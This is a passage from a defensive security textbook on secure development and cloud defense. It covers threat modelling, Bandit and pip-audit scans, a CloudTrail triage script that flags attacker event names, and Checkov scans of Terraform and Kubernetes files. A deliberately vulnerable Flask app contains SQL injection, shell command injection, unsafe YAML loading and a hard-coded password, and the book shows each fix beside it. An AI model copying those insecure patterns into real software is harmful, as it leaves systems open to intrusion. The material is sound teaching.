**OWASP**, the Open Worldwide Application Security Project, publishes free resources used everywhere: the **OWASP Top 10** list of the most critical web application risks (updated every few years), the **Application Security Verification Standard** (ASVS) with detailed testable requirements, the **Cheat Sheet Series** with practical guidance per topic, and **SAMM**, a maturity model for software security programs.

### 10.2 Threat modelling a design

Threat modelling (introduced in Chapter 1) is most valuable early, when changing the design is cheap. A lightweight session takes an hour: draw the system as a data-flow diagram (users, processes, data stores, external systems and the trust boundaries between them), then walk through each element asking what could go wrong using **STRIDE**.

**Worked example.** A team is building an internal web tool that lets IT staff look up users and ping hosts. Data flows from the browser to a Flask application, which queries a database and runs network commands. The session produced:

| STRIDE threat | Where | Example | Mitigation |
| --- | --- | --- | --- |
| Spoofing | Browser to app | Anyone on the network uses the tool | Single sign-on with MFA; restrict to the IT group |
| Tampering | App to database | SQL injection changes or reads data | Parameterised queries; least-privilege database account |
| Repudiation | App | Staff deny looking up a colleague's record | Audit log of every lookup, with user and time |
| Information disclosure | App responses | Error pages leak stack traces and secrets | Generic error pages; secrets in a vault, not code |
| Denial of service | Ping feature | Huge or many requests tie up the server | Rate limiting; timeouts on subprocesses |
| Elevation of privilege | Ping feature | Command injection runs shell commands as the app user | No shell; strict input validation; run as an unprivileged user |

Every row becomes a requirement or a test. The code in Section 10.4 shows several of these mistakes and their fixes.

### 10.3 Common vulnerability classes

Most real-world application vulnerabilities fall into a few classes. The fixes are well known; the hard part is applying them consistently.

| Class | Root cause | Fix |
| --- | --- | --- |
| Injection (SQL, OS command, LDAP, template) | Untrusted input mixed into a command or query | Parameterised queries; argument lists instead of shells; safe templating |
| Broken access control | Missing or wrong authorisation checks, such as changing an ID in a URL to see someone else's record | Check authorisation on the server for every request and object; deny by default |
| Cross-site scripting (XSS) | Untrusted data written into HTML or JavaScript | Context-aware output encoding (templating engines do this by default); Content Security Policy |
| Insecure deserialisation | Parsing untrusted data into objects (`pickle`, unsafe YAML, Java serialisation) | Use data-only formats and safe parsers |
| Server-side request forgery (SSRF) | The server fetches a URL the user controls, reaching internal services or cloud metadata | Allow-list destinations; block internal ranges; use IMDSv2 in the cloud (Chapter 11) |
| Secrets in code | Passwords and keys committed to repositories | Secret managers; scanning; rotate anything that leaked |
| Vulnerable components | Old libraries with known flaws | Dependency scanning and regular updates |
| Security misconfiguration | Debug modes, default credentials, verbose errors, open storage | Secure defaults; configuration review; infrastructure as code with policy checks |

### 10.4 Worked example: finding and fixing bugs with static analysis

Here is the internal tool from Section 10.2 as a developer might first write it. It works, and it contains six classic security bugs:

```python
"""app_vulnerable.py: a small internal tool with typical security bugs (do not deploy)."""
import sqlite3
import subprocess

import yaml
from flask import Flask, request

app = Flask(__name__)
DB_PASSWORD = "Winter2026!"                      # hard-coded secret


@app.route("/user")
def get_user():
    name = request.args.get("name", "")
    conn = sqlite3.connect("users.db")
    # SQL built by string formatting: SQL injection
    rows = conn.execute(f"SELECT id, email FROM users WHERE name = '{name}'").fetchall()
    return {"users": rows}


@app.route("/ping")
def ping():
    host = request.args.get("host", "")
    # User input passed to a shell: command injection
    out = subprocess.run(f"ping -c 1 {host}", shell=True, capture_output=True, text=True)
    return out.stdout


@app.route("/import", methods=["POST"])
def import_config():
    # yaml.load without a safe loader can construct arbitrary Python objects
    config = yaml.load(request.data, Loader=yaml.Loader)
    return {"keys": list(config)}


if __name__ == "__main__":
    app.run(host="0.0.0.0", debug=True)          # debug mode exposes an interactive console
```

**Bandit** is a free static analysis tool for Python that finds common security mistakes. Run with a compact output template:

```text
$ bandit -q app_vulnerable.py -f custom --msg-template "{line:>3} {severity:<6} {test_id} {msg}"
  3 LOW    B404 Consider possible security implications associated with the subprocess module.
  9 LOW    B105 Possible hardcoded password: 'Winter2026!'
 17 MEDIUM B608 Possible SQL injection vector through string-based query construction.
 25 HIGH   B602 subprocess call with shell=True identified, security issue.
 32 MEDIUM B506 Use of unsafe yaml load. Allows instantiation of arbitrary objects. Consider yaml.safe_load().
 37 HIGH   B201 A Flask app appears to be run with debug=True, which exposes the Werkzeug debugger and allows the execution of arbitrary code.
 37 MEDIUM B104 Possible binding to all interfaces.
```

Bandit found every bug: the hard-coded password (B105), the SQL built with an f-string (B608), the shell command containing user input (B602), the unsafe YAML load (B506), Flask's debug mode (B201, which exposes an interactive Python console to anyone who can trigger an error) and binding to all interfaces (B104). Here is the fixed version:

```python
"""app_fixed.py: the same tool with the bugs fixed."""
import ipaddress
import os
import sqlite3
import subprocess

import yaml
from flask import Flask, abort, request

app = Flask(__name__)
DB_PASSWORD = os.environ["DB_PASSWORD"]          # secret comes from the environment or a vault


@app.route("/user")
def get_user():
    name = request.args.get("name", "")
    conn = sqlite3.connect("users.db")
    # Parameterised query: the database treats name as data, never as SQL
    rows = conn.execute("SELECT id, email FROM users WHERE name = ?", (name,)).fetchall()
    return {"users": rows}


@app.route("/ping")
def ping():
    try:
        host = str(ipaddress.ip_address(request.args.get("host", "")))   # allow IP addresses only
    except ValueError:
        abort(400)
    # Argument list, no shell: nothing in host can be interpreted as a command
    out = subprocess.run(["ping", "-c", "1", host], capture_output=True, text=True, timeout=5)
    return out.stdout


@app.route("/import", methods=["POST"])
def import_config():
    config = yaml.safe_load(request.data)        # builds only plain data types
    if not isinstance(config, dict):
        abort(400)
    return {"keys": list(config)}


if __name__ == "__main__":
    app.run(host="127.0.0.1")
```

The fixes follow the table in Section 10.3: a parameterised query, an argument list with no shell plus validation that the input is an IP address, `yaml.safe_load`, the secret from the environment, no debug mode and a local-only bind. Running Bandit again:

```text
$ bandit -q app_fixed.py -f custom --msg-template "{line:>3} {severity:<6} {test_id} {msg}"
  5 LOW    B404 Consider possible security implications associated with the subprocess module.
 30 LOW    B607 Starting a process with a partial executable path
 30 LOW    B603 subprocess call - check for execution of untrusted input.
```

Three low-severity notices remain. They are reminders, not bugs: any use of `subprocess` (B404, B603) deserves review, and B607 suggests using the full path `/usr/bin/ping` so a modified `PATH` cannot substitute another program. Triage tool output like this: fix what is real, and record a reasoned decision for the rest (Bandit accepts a `# nosec B603` comment with a justification). Set the pipeline to fail on medium severity and above, so reminders do not block work but real bugs do:

```text
$ bandit -r src/ --severity-level medium -q    # src/ holds app_fixed.py
$ echo $?
0
$ bandit -r src/ --severity-level medium -q    # after adding app_vulnerable.py
$ echo $?
1
```

Static analysis (SAST) finds many bugs cheaply but not all: it cannot see broken access control logic, business logic flaws or most issues that depend on configuration. Combine it with code review, **dynamic testing** (DAST) of the running application with tools such as OWASP ZAP, and periodic penetration tests (the companion book *Web Application Hacking and Bug Bounty* covers the attacker's view).

### 10.5 Dependencies and software composition analysis

Modern applications are mostly other people's code: a small web service can pull in dozens of libraries, each with its own dependencies. **Software composition analysis** (SCA) compares your dependencies with vulnerability databases. For Python, `pip-audit` checks requirements against the Python Packaging Advisory Database and OSV. We audited a requirements file pinned to versions from a few years ago:

```text
$ cat requirements.txt
flask==2.2.2
requests==2.25.1
jinja2==3.1.2
pyyaml==6.0.1
$ pip-audit -r requirements.txt --no-deps --progress-spinner off
Found 38 known vulnerabilities in 5 packages
Name     Version ID              Fix Versions
-------- ------- --------------- ------------
flask    2.2.2   PYSEC-2023-62   2.2.5,2.3.2
...
```

(Two warnings suggesting hashed requirements are omitted.) Even with `--no-deps`, this version of pip-audit resolved and audited the whole dependency tree. The raw report lists some advisories more than once. Summarising the JSON output (`-f json`) by package shows the unique advisories and the newest fix version needed:

```text
$ jq -r '.dependencies[] | select(.vulns|length>0) | [.name, .version, ([.vulns[].id]|unique|length), ([.vulns[].fix_versions[]] | unique | sort_by(split(".")|map(tonumber)) | last)] | @tsv' audit.json
flask	2.2.2	2	3.1.3
idna	2.10	2	3.15
jinja2	3.1.2	5	3.1.6
requests	2.25.1	4	2.33.0
urllib3	1.26.20	7	2.8.0
```

Two things stand out. First, `idna` and `urllib3` were never listed in the requirements file; they are **transitive dependencies** pulled in by `requests`, and they carry half the advisories. You are responsible for code you did not choose directly. Second, the fix is usually just upgrading. With current versions (checked on the test machine in December 2026), the audit is clean:

```text
$ pip-audit -r requirements-fixed.txt --no-deps --progress-spinner off
No known vulnerabilities found
```

Practical rules for dependencies:

- **Pin versions with a lock file** (`requirements.txt` generated by `pip-compile` with hashes, `package-lock.json`, `poetry.lock`, `go.sum`) so builds are reproducible and a compromised new release cannot slip in silently.
- **Update regularly** with automated tools such as Dependabot or Renovate, which open pull requests for new versions; small frequent updates are far easier than a big jump every two years.
- **Prioritise by reachability and exploitation.** Not every vulnerable function is called by your code; tools increasingly report reachability. Apply the prioritisation ideas from Chapter 9.
- **Choose dependencies carefully.** Prefer maintained, widely used projects; check for recent releases, security policies and maintainers.

### 10.6 Software supply chain security

Attackers have learned that compromising one widely used component or build system reaches thousands of victims at once. Notable patterns include malicious packages with names close to popular ones (**typosquatting**), packages published under an internal library's name on a public registry so build tools pick them up (**dependency confusion**), hijacked maintainer accounts publishing poisoned versions, and compromised build pipelines injecting code into signed releases.

Defenses:

- **Software bill of materials (SBOM).** A machine-readable list of every component in a release, in **SPDX** or **CycloneDX** format. When the next critical library vulnerability is announced, an SBOM turns "are we affected?" into a search. Generate SBOMs in the build and keep them with each release.
- **SLSA** (Supply-chain Levels for Software Artifacts) defines levels of build integrity, centred on **provenance**: signed, verifiable records of how and from what source an artifact was built.
- **Signing.** Sign releases and container images, and verify signatures before deployment. **Sigstore** (with its `cosign` tool) makes signing practical by tying signatures to identities rather than long-lived keys.
- **Private registries and scoping.** Pull dependencies through an internal proxy registry, reserve your internal package names on public registries or use scoped names, and configure build tools to resolve internal names only internally.

### 10.7 Securing the pipeline

The CI/CD pipeline can read your code, holds deployment credentials and produces what runs in production. Treat it as a critical system:

- **Protect branches**: require reviews and passing checks before merging to the main branch; nobody pushes directly.
- **Least privilege for pipeline tokens.** Give the workflow token read-only permissions by default and grant more per job only where needed.
- **No long-lived cloud keys in the pipeline.** Use OpenID Connect (OIDC) federation so the pipeline receives short-lived credentials for one deployment.
- **Pin third-party actions and images** to immutable digests or commit SHAs, not tags, which their owners (or an attacker who takes over their account) can move.
- **Be careful with untrusted input.** Pull requests from forks, issue titles and branch names are attacker-controlled; never interpolate them into shell commands in workflows.

A minimal security workflow for the example project runs the three checks from this chapter on every pull request:

```yaml
# .github/workflows/security.yml: security checks on every pull request
name: security
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read            # least privilege for the workflow token

jobs:
  checks:
    runs-on: ubuntu-24.04
    steps:
      # In production, pin each action to a full commit SHA rather than a tag.
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0     # full history, so the secret scan sees every commit

      - uses: actions/setup-python@v5
        with:
          python-version: "3.13"

      - name: Install scanners
        run: pip install bandit pip-audit

      - name: Static analysis (fail on medium or higher)
        run: bandit -r src/ --severity-level medium

      - name: Dependency audit
        run: pip-audit -r requirements.txt

      - name: Secret scan
        uses: gitleaks/gitleaks-action@v2
        env:
          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
```

The YAML was validated with a parser; the workflow itself needs a GitHub repository to run. Note the `permissions: contents: read` line, which limits what a compromised step could do with the token, and the comment about pinning.

### 10.8 Secrets

Leaked credentials are one of the most common causes of cloud breaches. Keep secrets out of code entirely:

- Store them in a **secret manager** (HashiCorp Vault, AWS Secrets Manager, Azure Key Vault, Google Secret Manager, or the CI platform's secret store) and inject them at run time.
- **Scan for secrets** in every commit and in repository history with tools such as Gitleaks, TruffleHog or the platform's built-in push protection, which blocks the push before the secret lands.
- When a secret leaks, **rotate it first**, then clean up. Deleting the commit does not help: forks, clones, caches and attackers' scrapers may already have it. Automated scanners find secrets in public repositories within minutes of a push.

### 10.9 Responding to vulnerabilities in your software

Someone will eventually find a bug in your software. Make it easy for them to tell you:

- Publish a **vulnerability disclosure policy** that says how to report, what you promise (acknowledgement time, no legal action for good-faith research) and what is in scope.
- Add a **`security.txt`** file (RFC 9116) at `/.well-known/security.txt` on your websites with a contact address and a link to the policy.
- Fix, release and communicate: publish advisories, request CVE IDs where appropriate, and credit reporters.
- Do a **root-cause analysis** for serious bugs: why did the design, code review and tests miss it, and which practice will catch the next one?

### Key points

- Use the SSDF and OWASP resources as the backbone of a secure development program.
- Threat-model designs early with data-flow diagrams and STRIDE; each threat becomes a requirement or test.
- Parameterised queries, no shells, safe parsers, server-side authorisation and output encoding prevent most common vulnerability classes.
- Run SAST, SCA and secret scanning in CI, failing builds on real issues; add code review, DAST and penetration tests.
- Pin and update dependencies, including transitive ones; generate SBOMs; sign and verify artifacts.
- Secure the pipeline itself: protected branches, least-privilege tokens, OIDC instead of stored keys, pinned actions.
- Publish a disclosure policy and `security.txt`, and treat leaked secrets as compromised until rotated.

### Exercises

1. **(E)** Which STRIDE category does each threat belong to: an attacker changes the price of an item in a request; a user denies placing an order; an error page shows a database password?
2. **(E)** Why does deleting a commit that contained an API key not fix the leak?
3. **(M)** Add a `/file` endpoint to `app_fixed.py` that returns the contents of a report from a `reports/` folder given a `name` parameter, without allowing path traversal (`../../etc/passwd`). Run Bandit on it and write two tests: one that reads a valid report and one that proves traversal is blocked.
4. **(M)** Generate a CycloneDX SBOM for a small Python project using `pip-audit -f cyclonedx-json` or the `cyclonedx-py` tool, and identify which components are direct and which are transitive dependencies.
5. **(M)** Review the workflow in Section 10.7 and list three changes you would make before using it in production, with reasons.
6. **(H)** Run a one-hour threat modelling session (alone or with colleagues) on a real or lab application: draw the data-flow diagram, list at least eight threats with STRIDE, and rank them by risk with a mitigation for each.


## Chapter 11. Cloud and Container Defense

Cloud platforms change the shape of defense. There is no network perimeter you own, every change is an API call, and a single leaked key or misconfigured storage bucket can expose everything. The good news is that the cloud also gives defenders things they rarely had on premises: complete audit logs of every action, configuration you can scan as code, and the ability to rebuild systems from scratch in minutes. This chapter covers the shared responsibility model, identity, logging and detection, configuration scanning, and containers and Kubernetes, with worked examples on AWS-style data. The same ideas apply to Azure and Google Cloud under different names.

The Terraform files and Kubernetes manifests in this chapter were scanned with Checkov 3.4 on the test machine, and the CloudTrail triage script was run on sample records in CloudTrail's format. Nothing was deployed to a real cloud account.

### 11.1 Shared responsibility

The provider secures the cloud itself: data centres, hardware, the hypervisor and the managed services' internals. You secure what you put in it and how you configure it. Where the line falls depends on the service:

| You manage | IaaS (virtual machines) | PaaS (managed databases, functions) | SaaS (email, office suites) |
| --- | --- | --- | --- |
| Data and access to it | Yes | Yes | Yes |
| Identities and permissions | Yes | Yes | Yes |
| Application code and configuration | Yes | Yes | Configuration only |
| Operating system and patching | Yes | No | No |
| Network controls | Yes | Partly | No |

Two rows never move: **your data** and **your identities** are always your responsibility. Most cloud breaches come from those two rows, through stolen credentials, over-permissive access and storage exposed to the internet, not from flaws in the provider.

### 11.2 Identity is the perimeter

In the cloud, whoever holds valid credentials with the right permissions can do anything those permissions allow, from anywhere. Identity controls matter more than network controls.

- **Lock down the root or owner account.** Use it only for the few tasks that require it, protect it with a hardware MFA key, remove any access keys and alert on every use.
- **Use single sign-on** for people, through your identity provider (Chapter 3), with phishing-resistant MFA and short sessions. Avoid individual IAM users with passwords.
- **No long-lived access keys.** Workloads use roles: instance profiles, workload identities and OIDC federation for CI pipelines (Chapter 10) give short-lived credentials automatically. Long-lived keys leak through code, laptops and logs, and are behind a large share of cloud compromises.
- **Least privilege.** Grant specific actions on specific resources. Use the provider's access analysis tools (AWS IAM Access Analyzer, Azure's permission management features, Google's IAM Recommender) to find unused permissions and remove them.
- **Guardrails at the organisation level.** AWS Service Control Policies, Azure Policy and Google Organization Policies can forbid dangerous actions in every account regardless of local permissions: for example, no disabling of CloudTrail, no regions you do not use, no public storage.
- **Separate accounts or subscriptions** for production, development and security tooling, so a compromise in one does not reach the others. Keep logs in a dedicated security account that workload administrators cannot alter.

### 11.3 Logging and detection

Turn on the control-plane audit log everywhere, centrally, from day one:

| Provider | Control-plane audit log | Threat detection service |
| --- | --- | --- |
| AWS | CloudTrail (an organisation trail to a central, protected S3 bucket) | GuardDuty, Security Hub |
| Azure | Activity Log, plus Entra ID sign-in and audit logs | Microsoft Defender for Cloud, Sentinel |
| Google Cloud | Cloud Audit Logs (Admin Activity is always on; enable Data Access logs) | Security Command Center |

Add data-plane logs for what matters most (S3 data events or storage access logs for sensitive buckets, database audit logs), VPC or VNet **flow logs** for network visibility, and DNS query logs. Send everything to your SIEM (Chapter 6) and protect the log store with immutability and separate credentials, because attackers try to stop logging early.

High-value cloud detections:

- Root or owner account activity.
- Logging or detection disabled (`StopLogging`, `DeleteTrail`, GuardDuty detector deleted).
- New users, access keys or login profiles created by anyone other than your provisioning automation.
- Administrator policies attached, or trust policies changed so an outside account can assume a role.
- Storage made public, public access blocks removed, snapshots shared externally.
- Security groups opened to `0.0.0.0/0` on administrative ports.
- API calls from unusual locations, unusual user agents (scripting libraries rather than your tools) or Tor exit nodes.
- Bursts of `AccessDenied` errors, which often mean someone is exploring what a stolen credential can do.

### 11.4 Worked example: triaging a leaked access key

A developer accidentally committed the access key of the `ci-deployer` IAM user to a public repository. CloudTrail records every API call. A typical record looks like this:

```json
{
  "eventVersion": "1.10",
  "userIdentity": {
    "type": "IAMUser",
    "principalId": "AIDAEXAMPLECIDEPLOY01",
    "arn": "arn:aws:iam::111122223333:user/ci-deployer",
    "accountId": "111122223333",
    "userName": "ci-deployer",
    "accessKeyId": "AKIAIOSFODNN7EXAMPLE"
  },
  "eventTime": "2026-12-22T11:52:13Z",
  "eventSource": "iam.amazonaws.com",
  "eventName": "CreateUser",
  "awsRegion": "us-east-1",
  "sourceIPAddress": "185.220.101.47",
  "userAgent": "python-requests/2.32.3",
  "requestParameters": {
    "userName": "support-backup"
  },
  "responseElements": null,
  "eventType": "AwsApiCall",
  "recipientAccountId": "111122223333"
}
```

This script reads CloudTrail files, flags the high-risk patterns from Section 11.3 and prints a timeline:

```python
#!/usr/bin/env python3
"""cloudtrail_triage.py: flag high-risk AWS CloudTrail events and print a timeline.

Usage: python3 cloudtrail_triage.py cloudtrail.json [more files...]
Each file holds {"Records": [...]} as CloudTrail delivers it to S3.
"""
import json
import sys
from collections import Counter

EVASION = {"StopLogging", "DeleteTrail", "UpdateTrail", "PutEventSelectors",
           "DeleteFlowLogs", "DeleteDetector", "DisableSecurityHub"}
PERSISTENCE = {"CreateUser", "CreateLoginProfile", "CreateAccessKey", "UpdateAssumeRolePolicy"}
EXPOSURE = {"DeleteBucketPublicAccessBlock", "PutBucketPolicy", "PutBucketAcl",
            "ModifySnapshotAttribute", "ModifyDBSnapshotAttribute"}


def who(r):
    ui = r["userIdentity"]
    return "ROOT" if ui["type"] == "Root" else ui.get("userName") or ui.get("arn", "?")


def findings(r):
    name, req = r["eventName"], r.get("requestParameters") or {}
    if r["userIdentity"]["type"] == "Root":
        yield "HIGH", "root account used"
    if name == "ConsoleLogin" and (r.get("additionalEventData") or {}).get("MFAUsed") == "No" \
            and (r.get("responseElements") or {}).get("ConsoleLogin") == "Success":
        yield "MEDIUM", "console login without MFA"
    if name in EVASION:
        yield "CRITICAL", f"logging or detection disabled ({name})"
    if name in PERSISTENCE:
        target = req.get("userName", "")
        yield "HIGH", f"{name} for {target or 'self'}"
    if name in ("AttachUserPolicy", "AttachRolePolicy", "PutUserPolicy") and \
            "AdministratorAccess" in json.dumps(req):
        yield "CRITICAL", "administrator policy attached"
    if name == "AuthorizeSecurityGroupIngress" and "0.0.0.0/0" in json.dumps(req):
        yield "HIGH", "security group opened to the internet"
    if name in EXPOSURE:
        yield "HIGH", f"possible data exposure ({name})"


def main(paths):
    records = []
    for p in paths:
        with open(p) as f:
            records += json.load(f)["Records"]
    records.sort(key=lambda r: r["eventTime"])

    denied = Counter((who(r), r["sourceIPAddress"]) for r in records if r.get("errorCode") == "AccessDenied")
    for (user, ip), n in denied.items():
        if n >= 3:
            print(f"NOTE     {user} from {ip}: {n} AccessDenied errors (reconnaissance or a broken tool?)")
    print()
    for r in records:
        for level, text in findings(r):
            print(f"{r['eventTime']}  {level:<9}{who(r):<15}{r['sourceIPAddress']:<16}{text}")


if __name__ == "__main__":
    main(sys.argv[1:])
```

Running it on a day of sample records from the account:

```text
$ python3 cloudtrail_triage.py cloudtrail_sample.json
NOTE     ci-deployer from 185.220.101.47: 4 AccessDenied errors (reconnaissance or a broken tool?)

2026-12-22T09:30:05Z  MEDIUM   j.chen         203.0.113.200   console login without MFA
2026-12-22T11:52:13Z  HIGH     ci-deployer    185.220.101.47  CreateUser for support-backup
2026-12-22T11:52:40Z  CRITICAL ci-deployer    185.220.101.47  administrator policy attached
2026-12-22T11:53:02Z  HIGH     ci-deployer    185.220.101.47  CreateAccessKey for support-backup
2026-12-22T11:58:30Z  HIGH     support-backup 185.220.101.47  security group opened to the internet
2026-12-22T12:01:44Z  HIGH     support-backup 185.220.101.47  possible data exposure (DeleteBucketPublicAccessBlock)
2026-12-22T12:05:09Z  CRITICAL support-backup 185.220.101.47  logging or detection disabled (StopLogging)
2026-12-22T13:10:00Z  HIGH     ROOT           198.51.100.10   root account used
```

The story reads straight off the timeline:

1. From 11:40, `ci-deployer`'s key was used from `185.220.101.47` with a Python scripting user agent, not from the CI system's internal address. The caller tried listing buckets, users, secrets, databases and keys, and was denied several times. That is a stolen credential being explored.
2. At 11:52, the attacker created a new user, `support-backup`, gave it `AdministratorAccess` and created an access key for it. The CI user's permissions were too broad: a deployment identity should never be able to create users. The attacker now has persistence that survives rotating the leaked key.
3. Using the new user, they opened SSH to the internet, removed the public access block on the finance reports bucket and finally stopped CloudTrail logging.

Two other lines need attention but are not part of the attack: `j.chen` signed in to the console without MFA (an identity control gap to fix), and the root account was used at 13:10 from the office IP address, which should be checked with the account owner.

**Response** (Chapter 13 covers the process in depth): deactivate both access keys and the attacker's user (deactivate rather than delete at first, to preserve evidence), restart logging, restore the bucket's public access block and check its access logs for downloads, revert the security group, search CloudTrail across all regions for anything else either identity did, and only then rotate and rebuild. Finally fix the root cause: remove IAM permissions from the CI identity and move CI to OIDC so there is no long-lived key to leak.

### 11.5 Configuration as code and posture management

Most cloud environments are built with infrastructure as code (Terraform, CloudFormation, Bicep, Pulumi). That lets you check security before anything is deployed. **Checkov**, an open-source scanner, tests Terraform, CloudFormation, Kubernetes and other formats against hundreds of policies.

Here is a quick first draft of three resources: a storage bucket for finance reports, a security group for admin access and an IAM policy for an application:

```text
# A quick first draft: works, but insecure
resource "aws_s3_bucket" "reports" {
  bucket = "acme-finance-reports"
}

resource "aws_security_group" "admin" {
  name        = "admin-access"
  description = "Admin access"
  ingress {
    description = "SSH from anywhere"
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}

resource "aws_iam_policy" "app" {
  name = "app-policy"
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{
      Effect   = "Allow"
      Action   = "*"
      Resource = "*"
    }]
  })
}
```

```text
$ checkov -d insecure --framework terraform --compact --quiet
Passed checks: 9, Failed checks: 18, Skipped checks: 0
CKV_AWS_24: "Ensure no security groups allow ingress from 0.0.0.0:0 to port 22"
CKV_AWS_286: "Ensure IAM policies does not allow privilege escalation"
CKV_AWS_290: "Ensure IAM policies does not allow write access without constraints"
CKV_AWS_288: "Ensure IAM policies does not allow data exfiltration"
CKV_AWS_62: "Ensure IAM policies that allow full "*-*" administrative privileges are not created"
CKV_AWS_289: "Ensure IAM policies does not allow permissions management / resource exposure without constraints"
CKV_AWS_287: "Ensure IAM policies does not allow credentials exposure"
CKV_AWS_63: "Ensure no IAM policies documents allow "*" as a statement's actions"
CKV_AWS_355: "Ensure no IAM policies documents allow "*" as a statement's resource for restrictable actions"
CKV2_AWS_6: "Ensure that S3 bucket has a Public Access block"
CKV2_AWS_62: "Ensure S3 buckets should have event notifications enabled"
CKV2_AWS_5: "Ensure that Security Groups are attached to another resource"
CKV_AWS_18: "Ensure the S3 bucket has access logging enabled"
CKV2_AWS_61: "Ensure that an S3 bucket has a lifecycle configuration"
CKV2_AWS_40: "Ensure AWS IAM policy does not allow full IAM privileges"
CKV_AWS_144: "Ensure that S3 bucket has cross-region replication enabled"
CKV_AWS_21: "Ensure all data stored in the S3 bucket have versioning enabled"
CKV_AWS_145: "Ensure that S3 buckets are encrypted with KMS by default"
```

The scanner caught the three serious problems (SSH open to the world, an IAM policy granting every action on every resource, and a bucket without a public access block or encryption) and a set of operational recommendations. The fixed version blocks public access, encrypts with a customer-managed key that rotates, enables versioning, restricts SSH to the VPN range and grants the application exactly two actions on its own prefix:

```text
# The same resources with secure settings
resource "aws_s3_bucket" "reports" {
  bucket = "acme-finance-reports"
}

resource "aws_s3_bucket_public_access_block" "reports" {
  bucket                  = aws_s3_bucket.reports.id
  block_public_acls       = true
  block_public_policy     = true
  ignore_public_acls      = true
  restrict_public_buckets = true
}

resource "aws_s3_bucket_server_side_encryption_configuration" "reports" {
  bucket = aws_s3_bucket.reports.id
  rule {
    apply_server_side_encryption_by_default {
      sse_algorithm     = "aws:kms"
      kms_master_key_id = aws_kms_key.reports.arn
    }
  }
}

resource "aws_s3_bucket_versioning" "reports" {
  bucket = aws_s3_bucket.reports.id
  versioning_configuration {
    status = "Enabled"
  }
}

resource "aws_kms_key" "reports" {
  description         = "Key for finance reports"
  enable_key_rotation = true
}

resource "aws_security_group" "admin" {
  name        = "admin-access"
  description = "SSH from the corporate VPN range only"
  ingress {
    description = "SSH from VPN"
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["10.8.0.0/16"]
  }
}

resource "aws_iam_policy" "app" {
  name = "app-policy"
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{
      Sid      = "ReadWriteOwnReports"
      Effect   = "Allow"
      Action   = ["s3:GetObject", "s3:PutObject"]
      Resource = "${aws_s3_bucket.reports.arn}/app/*"
    }]
  })
}
```

```text
$ checkov -d secure --framework terraform --compact --quiet
Passed checks: 29, Failed checks: 6, Skipped checks: 0
CKV2_AWS_62: "Ensure S3 buckets should have event notifications enabled"
CKV_AWS_18: "Ensure the S3 bucket has access logging enabled"
CKV2_AWS_5: "Ensure that Security Groups are attached to another resource"
CKV2_AWS_64: "Ensure KMS key Policy is defined"
CKV2_AWS_61: "Ensure that an S3 bucket has a lifecycle configuration"
CKV_AWS_144: "Ensure that S3 bucket has cross-region replication enabled"
```

The six remaining findings are decisions rather than mistakes. Access logging on a finance bucket is worth adding; cross-region replication may or may not be justified; the security group is unattached only because this example has no instances. Record each decision: Checkov accepts an inline `#checkov:skip=CKV_AWS_144:Reason` comment, which keeps the reason next to the code. Run the scan in CI so insecure changes are caught in review.

For what is already deployed, use **cloud security posture management** (CSPM): the providers' own tools (AWS Security Hub, Microsoft Defender for Cloud, Google Security Command Center) or third-party products continuously check live configuration against benchmarks such as the CIS Foundations Benchmarks for each cloud.

### 11.6 Compute and network

- **Instance metadata.** Cloud VMs expose credentials through a metadata service at `169.254.169.254`. Server-side request forgery bugs (Chapter 10) let attackers steal them. On AWS, require **IMDSv2**, which needs a session token obtained with a PUT request and stops most SSRF attacks; other providers require a special header.
- **Security groups** are stateful host firewalls managed centrally. Deny by default, allow only what each tier needs, reference other security groups instead of IP ranges inside the VPC, and never allow administrative ports from `0.0.0.0/0`. Use a bastion with SSO or the provider's session manager instead of open SSH.
- **Private by default.** Put databases and internal services in private subnets with no public IPs, and use private endpoints for provider services so traffic does not cross the internet.
- **Patch and rebuild.** Build images from hardened, patched templates and replace instances rather than patching them in place where you can.

### 11.7 Containers

Containers share the host's kernel, so a container is a process with isolation, not a virtual machine. Secure them in layers:

- **Images**: start from minimal base images (distroless, Alpine or slim variants), scan them for vulnerabilities in CI and in the registry (Trivy, Grype and the registries' built-in scanners), sign them, and rebuild regularly to pick up fixes.
- **Build**: no secrets in images (they persist in layers), run as a non-root user (`USER 10001`), and keep only what the application needs.
- **Run**: no privileged containers, drop all Linux capabilities and add back only what is needed, read-only root filesystem, resource limits, and the default seccomp profile.

### 11.8 Kubernetes

Kubernetes adds a powerful control plane that must itself be secured:

- **API server access**: private endpoints, SSO for people, RBAC with least privilege, no `cluster-admin` for applications or day-to-day users.
- **Pod Security Standards**: the built-in Pod Security Admission controller enforces the *baseline* or *restricted* profile per namespace (label the namespace with `pod-security.kubernetes.io/enforce: restricted`). Use restricted for application namespaces.
- **Network policies**: by default every pod can talk to every other pod. Apply a default-deny policy per namespace and allow only required flows. Your network plugin must support NetworkPolicy.
- **Secrets**: enable encryption at rest for Kubernetes secrets, or use an external secret store; restrict who can read secrets through RBAC.
- **Admission control**: policy engines such as Kyverno or OPA Gatekeeper reject non-compliant workloads (unsigned images, `latest` tags, privileged pods) at deployment.
- **Audit logs and runtime detection**: enable Kubernetes audit logging and send it to the SIEM, and use a runtime tool such as Falco to detect shells spawned in containers, unexpected network connections and writes to sensitive paths.

**Worked example.** This deployment is typical of a first attempt:

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: reports-api
  namespace: finance
spec:
  replicas: 2
  selector:
    matchLabels: {app: reports-api}
  template:
    metadata:
      labels: {app: reports-api}
    spec:
      containers:
        - name: api
          image: registry.example.com/reports-api:latest
          securityContext:
            privileged: true
          ports:
            - containerPort: 8080
```

```text
$ checkov -d k8s-insecure --framework kubernetes --compact --quiet
Passed checks: 70, Failed checks: 19, Skipped checks: 0
CKV_K8S_12: "Memory requests should be set"
CKV_K8S_9: "Readiness Probe Should be Configured"
CKV_K8S_14: "Image Tag should be fixed - not latest or blank"
CKV_K8S_10: "CPU requests should be set"
CKV_K8S_11: "CPU limits should be set"
CKV_K8S_43: "Image should use digest"
CKV_K8S_37: "Minimize the admission of containers with capabilities assigned"
CKV_K8S_28: "Minimize the admission of containers with the NET_RAW capability"
CKV_K8S_16: "Container should not be privileged"
CKV_K8S_23: "Minimize the admission of root containers"
